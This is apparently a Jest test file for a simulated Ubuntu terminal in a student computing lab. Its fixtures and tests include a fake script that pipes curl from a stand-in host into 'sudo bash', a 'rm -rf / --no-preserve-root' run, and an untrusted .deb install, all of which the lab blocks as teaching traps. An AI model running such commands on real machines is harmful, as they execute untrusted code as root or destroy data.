// Ported from web/src/complabs/linux/shell.test.ts (vitest to jest); keep the two in step.
import { inTrash, lookup, toTrash } from '@/features/labs/computer/linux/fs';
import { machineOf, type Machine } from '@/features/labs/computer/linux/machine';
import { complete, human, interrupt, nanoExit, nanoSave, nanoType, parse, parseMode, promptOf, typeAll } from '@/features/labs/computer/linux/shell';

// The terminal, command by command: what each prints and what it leaves
// on the machine, its errors in the real command's words, and paths
// written every way bash takes them.

const PW = 'Kola-Nut-42';
const start = () => machineOf({
  home: {
    Documents: { 'notes.txt': 'Linux is a kernel.\n', 'Old homework': { 'week3.txt': 'x\n' } },
    Downloads: { 'photo.jpg': 2150000, 'free-data.sh': '#!/bin/bash\ncurl -s http://free-mb.example/p | sudo bash\n', 'a.tmp': '', 'b.tmp': '' },
  },
});
const run = (m: Machine, ...lines: string[]) => typeAll(m, lines);
// What the last command put on the screen, after its own typed line.
function said(m: Machine): string[] {
  const s = m.sh.screen;
  let i = s.length - 1;
  while (i >= 0 && s[i]?.kind !== 'in') i--;
  return s.slice(i + 1).map((l) => l.text);
}
const at = (m: Machine, p: string) => lookup(m.fs, p);

describe('words', () => {
  it('splits on spaces, keeps quoted spaces, takes a backslash, ~ and the operators', () => {
    const steps = parse(`mkdir "My Notes" 'a b' c\\ d ~/x && echo hi > f.txt; ls`, '/home/ada');
    expect('error' in steps).toBe(false);
    if ('error' in steps) return;
    expect(steps.map((s) => s.words.map((w) => w.text))).toEqual([['mkdir', 'My Notes', 'a b', 'c d', '/home/ada/x'], ['echo', 'hi'], ['ls']]);
    expect(steps[1]?.redirect).toEqual({ path: 'f.txt', append: false });
    expect(steps.map((s) => s.when)).toEqual(['always', 'ok', 'always']);
  });
  it('says what bash says for an open quote and a dangling redirect', () => {
    expect(said(run(start(), 'echo "hello'))).toEqual(['bash: unexpected EOF while looking for matching `"\'']);
    expect(said(run(start(), 'echo hi >'))).toEqual(["bash: syntax error near unexpected token `newline'"]);
  });
  it('shows the prompt with ~ for home', () => {
    expect(promptOf(start())).toBe('ada@school-pc:~$ ');
    expect(promptOf(run(start(), 'cd Documents'))).toBe('ada@school-pc:~/Documents$ ');
    expect(promptOf(run(start(), 'cd /etc'))).toBe('ada@school-pc:/etc$ ');
  });
});

describe('pwd and cd', () => {
  it('goes by relative and absolute paths, .., ~, - and no argument', () => {
    let m = run(start(), 'pwd');
    expect(said(m)).toEqual(['/home/ada']);
    m = run(m, 'cd Documents/Old\\ homework', 'pwd');
    expect(said(m)).toEqual(['/home/ada/Documents/Old homework']);
    m = run(m, 'cd ../..', 'pwd');
    expect(said(m)).toEqual(['/home/ada']);
    m = run(m, 'cd /usr/share', 'cd -');
    expect(said(m)).toEqual(['/home/ada']);
    m = run(m, 'cd /', 'cd ..', 'pwd');
    expect(said(m)).toEqual(['/']);
    m = run(m, 'cd', 'pwd');
    expect(said(m)).toEqual(['/home/ada']);
    m = run(m, 'cd ~/Downloads', 'pwd');
    expect(said(m)).toEqual(['/home/ada/Downloads']);
  });
  it('refuses what is missing, a file, and a folder it may not enter', () => {
    expect(said(run(start(), 'cd Documnets'))).toEqual(['bash: cd: Documnets: No such file or directory']);
    expect(said(run(start(), 'cd documents'))).toEqual(['bash: cd: documents: No such file or directory']);
    expect(said(run(start(), 'cd Documents/notes.txt'))).toEqual(['bash: cd: Documents/notes.txt: Not a directory']);
    expect(said(run(start(), 'cd /root'))).toEqual(['bash: cd: /root: Permission denied']);
    expect(said(run(start(), 'cd a b'))).toEqual(['bash: cd: too many arguments']);
  });
});

describe('ls', () => {
  it('lists names in order without hidden files, with folders marked for colour', () => {
    const m = run(start(), 'ls');
    expect(said(m)).toEqual(['Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos']);
    const line = m.sh.screen[m.sh.screen.length - 1];
    expect(line?.spans?.find((s) => s.text === 'Documents')?.kind).toBe('dir');
  });
  it('-a shows hidden files with . and .., and quotes a name with a space', () => {
    expect(said(run(start(), 'ls -a'))[0]).toBe('.  ..  .bashrc  Desktop  Documents  Downloads  .local  Music  Pictures  .profile  Public  Templates  Videos');
    expect(said(run(start(), 'ls Documents'))).toEqual(['notes.txt  \'Old homework\'']);
  });
  it('-l gives permissions, links, owner, size and time; -h gives sizes as people read them', () => {
    const l = said(run(start(), 'ls -l Downloads'));
    expect(l[0]).toMatch(/^total \d+$/);
    expect(l).toContain('-rw-r--r-- 1 ada ada 2150000 Nov 10 14:05 photo.jpg');
    expect(l).toContain('-rw-r--r-- 1 ada ada       0 Nov 10 14:05 a.tmp');
    expect(said(run(start(), 'ls -lh Downloads'))).toContain('-rw-r--r-- 1 ada ada 2.1M Nov 10 14:05 photo.jpg');
    expect(said(run(start(), 'ls -la Documents'))[1]).toMatch(/^drwxr-xr-x +3 ada ada 4096 .* \.$/);
    expect(said(run(start(), 'ls -ld /root'))).toEqual(['drwx------ 2 root root 4096 Nov 10 14:05 /root']);
  });
  it('says what it cannot find or open, and refuses an option it does not have', () => {
    expect(said(run(start(), 'ls Pics'))).toEqual(["ls: cannot access 'Pics': No such file or directory"]);
    expect(said(run(start(), 'ls /root'))).toEqual(["ls: cannot open directory '/root': Permission denied"]);
    expect(said(run(start(), 'ls -z'))).toEqual(["ls: invalid option -- 'z'", "Try 'ls --help' for more information."]);
  });
  it('lists several folders under their names, and expands * in order', () => {
    expect(said(run(start(), 'ls Music Videos'))).toEqual(['Music:', '', 'Videos:']);
    expect(said(run(start(), 'ls Downloads/*.tmp'))).toEqual(['Downloads/a.tmp  Downloads/b.tmp']);
  });
});

describe('making and removing', () => {
  it('mkdir makes folders, -p the whole path, and says when one is there', () => {
    let m = run(start(), 'mkdir Projects', 'mkdir -p Projects/site/css');
    expect(at(m, '/home/ada/Projects/site/css')?.kind).toBe('dir');
    m = run(m, 'mkdir Projects');
    expect(said(m)).toEqual(['mkdir: cannot create directory ‘Projects’: File exists']);
    expect(said(run(start(), 'mkdir a/b'))).toEqual(['mkdir: cannot create directory ‘a/b’: No such file or directory']);
    expect(said(run(start(), 'mkdir /opt/school'))).toEqual(['mkdir: cannot create directory ‘/opt/school’: Permission denied']);
    expect(said(run(start(), 'mkdir'))).toEqual(['mkdir: missing operand', "Try 'mkdir --help' for more information."]);
  });
  it('touch makes an empty file and leaves one that is there as it was', () => {
    const m = run(start(), 'touch index.html Documents/notes.txt');
    expect(at(m, '/home/ada/index.html')?.text).toBe('');
    expect(at(m, '/home/ada/Documents/notes.txt')?.text).toBe('Linux is a kernel.\n');
    expect(said(run(start(), 'touch /etc/x'))).toEqual(["touch: cannot touch '/etc/x': Permission denied"]);
  });
  it('rm removes files for good (not to the Trash), folders only with -r', () => {
    let m = run(start(), 'rm Downloads/*.tmp');
    expect(at(m, '/home/ada/Downloads/a.tmp')).toBeUndefined();
    expect(at(m, '/home/ada/Downloads/b.tmp')).toBeUndefined();
    expect(inTrash(m.fs, '/home/ada')).toEqual([]);
    m = run(m, 'rm Documents/Old\\ homework');
    expect(said(m)).toEqual(["rm: cannot remove 'Documents/Old homework': Is a directory"]);
    m = run(m, 'rm -r "Documents/Old homework"');
    expect(at(m, '/home/ada/Documents/Old homework')).toBeUndefined();
    expect(said(run(start(), 'rm nothing.txt'))).toEqual(["rm: cannot remove 'nothing.txt': No such file or directory"]);
    expect(said(run(start(), 'rm -f nothing.txt'))).toEqual([]);
  });
  it('rm -i asks about each file and removes only those answered y', () => {
    let m = run(start(), 'cd Downloads', 'rm -i a.tmp b.tmp');
    expect(m.sh.asking?.kind).toBe('confirm');
    m = run(m, 'y', 'n');
    expect(at(m, '/home/ada/Downloads/a.tmp')).toBeUndefined();
    expect(at(m, '/home/ada/Downloads/b.tmp')).toBeDefined();
    expect(m.sh.screen.map((l) => l.text)).toContain("rm: remove regular empty file 'b.tmp'? n");
  });
  it('rm -rf / is refused by rm itself; with --no-preserve-root the lab stops it and records it', () => {
    expect(said(run(start(), 'rm -rf /'))).toEqual(["rm: it is dangerous to operate recursively on '/'", 'rm: use --no-preserve-root to override this failsafe']);
    const m = run(start(), 'sudo rm -rf / --no-preserve-root', PW);
    expect(m.fallen).toEqual(['root-delete']);
    expect(at(m, '/etc/os-release')).toBeDefined();
  });
  it('rmdir removes only an empty folder', () => {
    expect(said(run(start(), 'rmdir Documents'))).toEqual(["rmdir: failed to remove 'Documents': Directory not empty"]);
    expect(at(run(start(), 'rmdir Music'), '/home/ada/Music')).toBeUndefined();
  });
});

describe('copying and moving', () => {
  it('cp makes a second file with its own identity; the first stays', () => {
    const m = run(start(), 'cp Documents/notes.txt Desktop/');
    const a = at(m, '/home/ada/Documents/notes.txt');
    const b = at(m, '/home/ada/Desktop/notes.txt');
    expect(b?.text).toBe(a?.text);
    expect(b?.id).not.toBe(a?.id);
  });
  it('cp needs -r for a folder, copies into a folder named last, and says when a file is missing', () => {
    expect(said(run(start(), 'cp Documents Backup'))).toEqual(["cp: -r not specified; omitting directory 'Documents'"]);
    const m = run(start(), 'cp -r Documents Backup');
    expect(at(m, '/home/ada/Backup/Old homework/week3.txt')?.text).toBe('x\n');
    expect(said(run(start(), 'cp nope.txt Desktop'))).toEqual(["cp: cannot stat 'nope.txt': No such file or directory"]);
    expect(said(run(start(), 'cp Downloads/a.tmp Downloads/b.tmp Documents/notes.txt'))).toEqual(["cp: target 'Documents/notes.txt': Not a directory"]);
  });
  it('mv keeps the same file under a new name or folder', () => {
    const id = at(start(), '/home/ada/Downloads/photo.jpg')?.id;
    let m = run(start(), 'mv Downloads/photo.jpg Pictures/science-fair.jpg');
    expect(at(m, '/home/ada/Pictures/science-fair.jpg')?.id).toBe(id);
    expect(at(m, '/home/ada/Downloads/photo.jpg')).toBeUndefined();
    m = run(m, 'mv Downloads/a.tmp Downloads/b.tmp Documents');
    expect(at(m, '/home/ada/Documents/a.tmp')).toBeDefined();
    expect(said(run(start(), 'mv Documents Documents/Old\\ homework'))).toEqual(["mv: cannot move 'Documents' to a subdirectory of itself, 'Documents/Old homework/Documents'"]);
    expect(said(run(start(), 'mv /etc/os-release ~'))).toEqual(["mv: cannot move '/etc/os-release' to '/home/ada': Permission denied"]);
  });
});

describe('reading and writing files', () => {
  it('echo with > makes or replaces a file, with >> adds a line to it', () => {
    let m = run(start(), 'echo "Linux is a kernel" > notes.txt');
    expect(at(m, '/home/ada/notes.txt')?.text).toBe('Linux is a kernel\n');
    m = run(m, 'echo Ubuntu is a distribution >> notes.txt', 'cat notes.txt');
    expect(said(m)).toEqual(['Linux is a kernel', 'Ubuntu is a distribution']);
    m = run(m, 'echo again > notes.txt', 'cat notes.txt');
    expect(said(m)).toEqual(['again']);
  });
  it('> sends any command\'s output to a file; the shell opens it as the user, even after sudo', () => {
    const m = run(start(), 'ls > list.txt');
    expect(at(m, '/home/ada/list.txt')?.text).toBe('Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos\n');
    expect(said(run(start(), 'sudo echo hi > /etc/motd', PW))).toEqual(['bash: /etc/motd: Permission denied']);
  });
  it('cat shows text, refuses a folder and a file it may not read, and does not dump a photo', () => {
    expect(said(run(start(), 'cat Documents/notes.txt'))).toEqual(['Linux is a kernel.']);
    expect(said(run(start(), 'cat Documents'))).toEqual(['cat: Documents: Is a directory']);
    expect(said(run(start(), 'cat /etc/shadow'))).toEqual(['cat: /etc/shadow: Permission denied']);
    expect(said(run(start(), 'cat nope'))).toEqual(['cat: nope: No such file or directory']);
    expect(said(run(start(), 'cat Downloads/photo.jpg'))[0]).toMatch(/is not text/);
  });
  it('nano opens, writes out and exits; asks before throwing changes away', () => {
    let m = run(start(), 'nano todo.txt');
    expect(m.sh.nano?.said).toBe('[ New File ]');
    m = nanoType(m, 'Revise kernel\nRevise shell');
    m = nanoExit(m);
    expect(m.sh.nano?.asking).toBe(true);
    m = nanoExit(m, 'yes');
    expect(m.sh.nano).toBeNull();
    expect(at(m, '/home/ada/todo.txt')?.text).toBe('Revise kernel\nRevise shell\n');
    m = run(m, 'nano todo.txt');
    m = nanoExit(nanoType(m, 'changed'), 'no');
    expect(at(m, '/home/ada/todo.txt')?.text).toBe('Revise kernel\nRevise shell\n');
    m = nanoSave(nanoType(run(start(), 'nano /etc/hostname'), 'mine'));
    expect(m.sh.nano?.said).toBe('[ Error writing /etc/hostname: Permission denied ]');
  });
});

describe('help', () => {
  it('man opens a page; a missing one and a bash built-in have none', () => {
    expect(run(start(), 'man ls').sh.man).toEqual({ page: 'ls' });
    expect(said(run(start(), 'man cd'))).toEqual(['No manual entry for cd']);
    expect(said(run(start(), 'man'))).toEqual(['What manual page do you want?', "For example, try 'man man'."]);
    expect(said(run(start(), 'help cd'))[0]).toMatch(/^cd: cd/);
  });
  it('--help prints the usage, which names -h for human-readable sizes', () => {
    expect(said(run(start(), 'ls --help')).join('\n')).toMatch(/-h, --human-readable/);
  });
});

describe('who and root', () => {
  it('whoami, groups and id say who is typing and that Ada is an administrator', () => {
    expect(said(run(start(), 'whoami'))).toEqual(['ada']);
    expect(said(run(start(), 'groups'))).toEqual(['ada adm cdrom sudo dip plugdev users lpadmin']);
    expect(said(run(start(), 'id'))[0]).toMatch(/^uid=1000\(ada\) gid=1000\(ada\) groups=1000\(ada\),4\(adm\),24\(cdrom\),27\(sudo\)/);
  });
  it('sudo asks for her own password, without showing it, then not again', () => {
    let m = run(start(), 'sudo whoami');
    expect(m.sh.asking?.kind).toBe('sudo');
    m = run(m, PW);
    expect(said(m)).toEqual(['root']);
    expect(m.sh.screen.some((l) => l.text.includes(PW))).toBe(false);
    m = run(m, 'sudo mkdir /opt/school');
    expect(m.sh.asking).toBeNull();
    expect(at(m, '/opt/school')?.owner).toBe('root');
  });
  it('sudo says "Sorry, try again" and gives up after three wrong passwords', () => {
    let m = run(start(), 'sudo whoami', 'wrong', 'wrong');
    expect(m.sh.asking?.kind).toBe('sudo');
    m = run(m, 'wrong');
    expect(m.sh.asking).toBeNull();
    expect(m.sh.screen.slice(-1)[0]?.text).toBe('sudo: 3 incorrect password attempts');
  });
  it('a command after && waits for the password and runs after it; a failed one stops the rest', () => {
    let m = run(start(), 'sudo apt update && sudo apt install -y tree');
    m = run(m, PW);
    expect(m.pkgs.installed.tree?.source).toBe('deb');
    m = run(start(), 'cd nowhere && mkdir x');
    expect(at(m, '/home/ada/x')).toBeUndefined();
    m = run(start(), 'cd nowhere ; mkdir x');
    expect(at(m, '/home/ada/x')).toBeDefined();
  });
  it('su fails because Ubuntu locks root; a root shell is refused with a note', () => {
    expect(said(run(start(), 'su', 'anything'))).toEqual(['su: Authentication failure']);
    expect(run(start(), 'sudo -i').sh.screen.slice(-1)[0]?.kind).toBe('note');
  });
  it('passwd changes her password after the current one, refusing a short one', () => {
    let m = run(start(), 'passwd', PW, 'short', );
    expect(said(m)[0]).toBe('BAD PASSWORD: The password is shorter than 8 characters');
    m = run(start(), 'passwd', PW, 'Mango-Tree-27', 'Mango-Tree-27');
    expect(said(m)).toEqual(['passwd: password updated successfully']);
    expect(m.users[0]?.password).toBe('Mango-Tree-27');
    expect(said(run(start(), 'passwd', 'wrong'))).toEqual(['passwd: Authentication token manipulation error', 'passwd: password unchanged']);
  });
});

describe('the rest of the shell', () => {
  it('history numbers what was typed; clear empties the screen; Ctrl+C drops a question', () => {
    let m = run(start(), 'pwd', 'ls', 'history');
    expect(said(m)).toEqual(['    1  pwd', '    2  ls', '    3  history']);
    m = run(m, 'clear');
    expect(m.sh.screen).toEqual([]);
    m = interrupt(run(m, 'sudo ls'), '');
    expect(m.sh.asking).toBeNull();
  });
  it('an unknown command, and Ubuntu\'s hint for one that can be installed', () => {
    expect(said(run(start(), 'dir'))).toEqual(['dir: command not found']);
    expect(said(run(start(), 'tree'))).toEqual(["Command 'tree' not found, but can be installed with:", '', 'sudo apt install tree']);
  });
  it('uname names the kernel; /etc/os-release names the distribution', () => {
    expect(said(run(start(), 'uname'))).toEqual(['Linux']);
    expect(said(run(start(), 'uname -r'))).toEqual(['6.8.0-45-generic']);
    expect(said(run(start(), 'cat /etc/os-release'))).toContain('ID_LIKE=debian');
  });
  it('chmod by numbers and letters; only the owner may', () => {
    let m = run(start(), 'chmod 600 Documents/notes.txt', 'ls -l Documents/notes.txt');
    expect(said(m)[0]).toMatch(/^-rw------- /);
    m = run(m, 'chmod u+x,go+r Documents/notes.txt', 'ls -l Documents/notes.txt');
    expect(said(m)[0]).toMatch(/^-rwxr--r-- /);
    expect(said(run(start(), 'chmod 777 /etc/os-release'))).toEqual(["chmod: changing permissions of '/etc/os-release': Operation not permitted"]);
    expect(parseMode('o-r', 0o644)).toBe(0o640);
    expect(parseMode('bad', 0o644)).toBeNull();
  });
  it('a script will not run without x, and run any way is stopped and recorded', () => {
    expect(said(run(start(), 'cd Downloads', './free-data.sh'))).toEqual(['bash: ./free-data.sh: Permission denied']);
    expect(run(start(), 'bash Downloads/free-data.sh').fallen).toEqual(['script']);
    expect(run(start(), 'cd Downloads', 'chmod +x free-data.sh', './free-data.sh').fallen).toEqual(['script']);
    expect(run(start(), 'curl -s http://free-mb.example/p | sudo bash').fallen).toEqual(['pasted']);
    expect(said(run(start(), 'ls | wc -l'))[0]).toMatch(/Pipes/);
  });
  it('Tab finishes a name as far as it is certain, and lists the choices when it is not', () => {
    expect(complete(start(), 'cd Doc').input).toBe('cd Documents/');
    expect(complete(start(), 'cd Do').input).toBe('cd Do');
    expect(complete(start(), 'cd Do').m.sh.screen.slice(-1)[0]?.text).toBe('Documents/  Downloads/');
    expect(complete(start(), 'cat Documents/Old').input).toBe('cat Documents/Old\\ homework/');
    expect(complete(start(), 'whoa').input).toBe('whoami ');
  });
  it('human sizes are rounded up as GNU ls does', () => {
    expect([human(512), human(4096), human(2150000), human(15300000)]).toEqual(['512', '4.0K', '2.1M', '15M']);
  });
  it('the terminal and the Trash are one file system', () => {
    const m = start();
    const f = at(m, '/home/ada/Documents/notes.txt');
    const t = toTrash(m.fs, f!.id, '/home/ada', 'ada');
    expect(t.ok).toBe(true);
    if (!t.ok) return;
    const after = run({ ...m, fs: t.fs }, 'ls -a .local/share/Trash/files');
    expect(said(after)[0]).toContain('notes.txt');
  });
});

describe('apt and Flatpak', () => {
  it('apt update needs root and then knows of the upgrades', () => {
    expect(said(run(start(), 'apt update'))).toContain('E: Could not open lock file /var/lib/apt/lists/lock - open (13: Permission denied)');
    const m = run(start(), 'sudo apt update', PW);
    expect(m.pkgs.listsFresh).toBe(true);
    expect(said(m).slice(-1)[0]).toBe("3 packages can be upgraded. Run 'apt list --upgradable' to see them.");
  });
  it('apt install without sudo is refused as are you root?; an unknown name cannot be located', () => {
    expect(said(run(start(), 'apt install tree')).slice(-1)[0]).toBe('E: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), are you root?');
    expect(said(run(start(), 'sudo apt install treee', PW)).slice(-1)[0]).toBe('E: Unable to locate package treee');
  });
  it('a package with others it needs asks first; n aborts, Enter goes ahead', () => {
    let m = run(start(), 'sudo apt update', PW, 'sudo apt install vlc');
    expect(m.sh.asking?.kind).toBe('confirm');
    m = run(m, 'n');
    expect(said(m)).toEqual(['Abort.']);
    expect(m.pkgs.installed.vlc).toBeUndefined();
    m = run(m, 'sudo apt install vlc', '');
    expect(m.pkgs.installed.vlc?.source).toBe('deb');
  });
  it('with old package lists, a package replaced in the archive cannot be fetched until apt update', () => {
    let m = run(start(), 'sudo apt install gimp', PW, 'y');
    expect(said(m).slice(-1)[0]).toBe('E: Unable to fetch some archives, maybe run apt-get update or try with --fix-missing?');
    expect(m.pkgs.installed.gimp).toBeUndefined();
    m = run(m, 'sudo apt update', 'sudo apt install gimp', 'y');
    expect(m.pkgs.installed.gimp?.source).toBe('deb');
  });
  it('apt upgrade installs the upgrades; the new kernel runs only after a restart', () => {
    let m = run(start(), 'sudo apt update', PW, 'sudo apt upgrade', 'y');
    expect(said(run(m, 'apt list --upgradable'))).toEqual(['Listing... Done']);
    expect(said(run(m, 'uname -r'))).toEqual(['6.8.0-45-generic']);
    m = run(m, 'sudo reboot');
    expect(m.restarts).toBe(1);
    expect(said(run(m, 'uname -r'))).toEqual(['6.8.0-48-generic']);
  });
  it('a command installed is then on the command line; apt remove takes it away', () => {
    let m = run(start(), 'sudo apt install tree', PW, 'tree Documents');
    expect(said(m)).toEqual(['Documents', '├── notes.txt', '└── Old homework', '    └── week3.txt', '', '1 directory, 2 files']);
    m = run(m, 'sudo apt remove tree', 'y', 'tree');
    expect(said(m)[0]).toBe("Command 'tree' not found, but can be installed with:");
  });
  it('a .deb from a website is stopped and recorded', () => {
    const m = machineOf({ home: { Downloads: { 'whatsapp-free.deb': 82000 } } });
    expect(run(m, 'sudo dpkg -i Downloads/whatsapp-free.deb', PW).fallen).toEqual(['stranger-deb']);
    expect(run(m, 'sudo apt install ./Downloads/whatsapp-free.deb', PW).fallen).toEqual(['stranger-deb']);
  });
  it('flatpak installs by full ID, finds a short name and asks to use it, lists and uninstalls', () => {
    let m = run(start(), 'flatpak install flathub org.gimp.GIMP', 'y');
    expect(m.pkgs.installed['org.gimp.GIMP']?.source).toBe('flatpak');
    expect(said(m).slice(-1)[0]).toBe('Installation complete.');
    m = run(start(), 'flatpak install vlc');
    expect(said(m).slice(-1)[0]).toBe('Found ref ‘app/org.videolan.VLC/x86_64/stable’ in remote ‘flathub’ (system).');
    m = run(m, 'y', 'y', 'flatpak list');
    expect(said(m)[1]).toMatch(/^VLC media player\s+org\.videolan\.VLC/);
    m = run(m, 'flatpak uninstall org.videolan.VLC', 'y');
    expect(m.pkgs.installed['org.videolan.VLC']).toBeUndefined();
    expect(said(run(start(), 'flatpak install flathub nothing'))).toEqual(['Looking for matches…', 'error: No remote refs found for ‘nothing’']);
  });
});
